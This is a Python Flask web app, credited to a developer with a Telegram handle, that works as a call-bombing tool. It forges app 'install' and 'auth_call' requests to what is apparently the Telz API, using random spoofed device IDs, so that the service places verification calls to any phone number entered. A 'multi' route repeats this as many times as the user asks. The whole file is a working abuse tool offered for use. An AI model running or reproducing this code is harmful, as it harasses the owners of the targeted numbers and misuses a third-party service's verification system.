from flask import Flask, request, jsonify, render_template_string
import requests
import time
import uuid
import random
import string
import json

app = Flask(__name__)

HTML_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>Call API UI</title>
    <style>
        body {
            font-family: Arial;
            text-align: center;
            margin-top: 50px;
            background: #f4f4f4;
        }
        input, button {
            padding: 10px;
            margin: 10px;
            width: 250px;
            border-radius: 8px;
            border: 1px solid #ccc;
        }
        button {
            cursor: pointer;
            background: #007bff;
            color: white;
        }
        pre {
            background: black;
            color: #00ff00;
            padding: 10px;
            width: 300px;
            margin: auto;
            border-radius: 10px;
        }
    </style>
</head>
<body>

<h2>📞 Call API UI</h2>

<input type="text" id="phone" placeholder="Enter phone number"><br>
<input type="number" id="count" placeholder="Count (for multi)" value="1"><br>

<button onclick="sendCall()">Send Call</button>
<button onclick="multiCall()">Multi Call</button>

<pre id="result"></pre>

<script>
const BASE_URL = "";

async function sendCall() {
    const phone = document.getElementById("phone").value;
    document.getElementById("result").innerText = "Sending...";

    try {
        const res = await fetch(`/call?phone=${phone}`);
        const data = await res.json();
        document.getElementById("result").innerText = JSON.stringify(data, null, 2);
    } catch (e) {
        document.getElementById("result").innerText = "Error";
    }
}

async function multiCall() {
    const phone = document.getElementById("phone").value;
    const count = document.getElementById("count").value;

    document.getElementById("result").innerText = "Sending multiple...";

    try {
        const res = await fetch(`/multi?phone=${phone}&count=${count}`);
        const data = await res.json();
        document.getElementById("result").innerText = JSON.stringify(data, null, 2);
    } catch (e) {
        document.getElementById("result").innerText = "Error";
    }
}
</script>

</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(HTML_PAGE)

@app.route('/call')
def call():
    # الحصول على رقم الهاتف من الباراميتر
    phone = request.args.get('phone')
    
    if not phone:
        return {
            "result": "Phone number is required",
            "developer": "Adel Fox",
            "telegram": "@Opps_Error"
        }
    
    try:
        # إنشاء بيانات عشوائية للجهاز
        android_id = ''.join(random.choices(string.ascii_lowercase + string.digits, k=16))
        uuid_val = str(uuid.uuid4())
        timestamp = int(time.time() * 1000)
        
        # إعدادات
        APP_VERSION = "17.5.17"
        OS_VERSION = "9"
        LANGUAGE = "ar"
        BASE_URL = "https://api.telz.com/app"
        HEADERS = {
            'User-Agent': f"Telz-Android/{APP_VERSION}",
            'Content-Type': "application/json"
        }
        
        # 1. إرسال طلب التثبيت
        install_payload = {
            "android_id": android_id,
            "app_version": APP_VERSION,
            "event": "install",
            "google_exists": "yes",
            "os": "android",
            "os_version": OS_VERSION,
            "play_market": True,
            "ts": timestamp,
            "uuid": uuid_val
        }
        
        install_response = requests.post(
            f"{BASE_URL}/install", 
            data=json.dumps(install_payload), 
            headers=HEADERS
        )
        
        # 2. إرسال طلب المكالمة
        call_payload = {
            "android_id": android_id,
            "app_version": APP_VERSION,
            "attempt": "0",
            "event": "auth_call",
            "lang": LANGUAGE,
            "os": "android",
            "os_version": OS_VERSION,
            "phone": f"+{phone}",
            "ts": timestamp,
            "uuid": uuid_val
        }
        
        call_response = requests.post(
            f"{BASE_URL}/auth_call", 
            data=json.dumps(call_payload), 
            headers=HEADERS
        )
        
        # طباعة الرد للكونسول
        print(f"Install Response: {install_response.text}")
        print(f"Call Response: {call_response.text}")
        
        # التحقق من النتيجة
        if install_response.ok and "ok" in install_response.text and call_response.ok and "ok" in call_response.text:
            return {
                "result": "Call sent successfully",
                "developer": "Adel Fox",
                "telegram": "@Opps_Error",
                "phone": phone
            }
        else:
            return {
                "result": "Failed to send call",
                "developer": "Adel Fox",
                "telegram": "@Opps_Error"
            }
            
    except Exception as e:
        return {
            "result": f"Error: {str(e)}",
            "developer": "Adel Fox",
            "telegram": "@Opps_Error"
        }

@app.route('/multi')
def multi():
    # الحصول على الباراميترات
    phone = request.args.get('phone')
    count = request.args.get('count', 1)
    
    if not phone:
        return {
            "result": "Phone number is required",
            "developer": "Adel Fox",
            "telegram": "@Opps_Error"
        }
    
    try:
        count = int(count)
        results = []
        
        for i in range(count):
            try:
                # إرسال طلب واحد
                response = call_single_request(phone)
                results.append(response)
                
                # انتظار 60 ثانية بين المحاولات
                if i < count - 1:
                    time.sleep(60)
                    
            except Exception as e:
                results.append(f"Attempt {i+1} failed: {str(e)}")
        
        return {
            "result": f"Processed {len(results)} attempts",
            "attempts": results,
            "developer": "Adel Fox",
            "telegram": "@Opps_Error"
        }
        
    except Exception as e:
        return {
            "result": f"Error: {str(e)}",
            "developer": "Adel Fox",
            "telegram": "@Opps_Error"
        }

def call_single_request(phone):
    """دالة مساعدة لإرسال طلب واحد"""
    # إنشاء بيانات عشوائية للجهاز
    android_id = ''.join(random.choices(string.ascii_lowercase + string.digits, k=16))
    uuid_val = str(uuid.uuid4())
    timestamp = int(time.time() * 1000)
    
    # إعدادات
    APP_VERSION = "17.5.17"
    OS_VERSION = "9"
    LANGUAGE = "ar"
    BASE_URL = "https://api.telz.com/app"
    HEADERS = {
        'User-Agent': f"Telz-Android/{APP_VERSION}",
        'Content-Type': "application/json"
    }
    
    # 1. إرسال طلب التثبيت
    install_payload = {
        "android_id": android_id,
        "app_version": APP_VERSION,
        "event": "install",
        "google_exists": "yes",
        "os": "android",
        "os_version": OS_VERSION,
        "play_market": True,
        "ts": timestamp,
        "uuid": uuid_val
    }
    
    install_response = requests.post(
        f"{BASE_URL}/install", 
        data=json.dumps(install_payload), 
        headers=HEADERS
    )
    
    # 2. إرسال طلب المكالمة
    call_payload = {
        "android_id": android_id,
        "app_version": APP_VERSION,
        "attempt": "0",
        "event": "auth_call",
        "lang": LANGUAGE,
        "os": "android",
        "os_version": OS_VERSION,
        "phone": f"+{phone}",
        "ts": timestamp,
        "uuid": uuid_val
    }
    
    call_response = requests.post(
        f"{BASE_URL}/auth_call", 
        data=json.dumps(call_payload), 
        headers=HEADERS
    )
    
    if install_response.ok and "ok" in install_response.text and call_response.ok and "ok" in call_response.text:
        return "Success"
    else:
        return "Failed"

if __name__ == '__main__':
    app.run(debug=True)
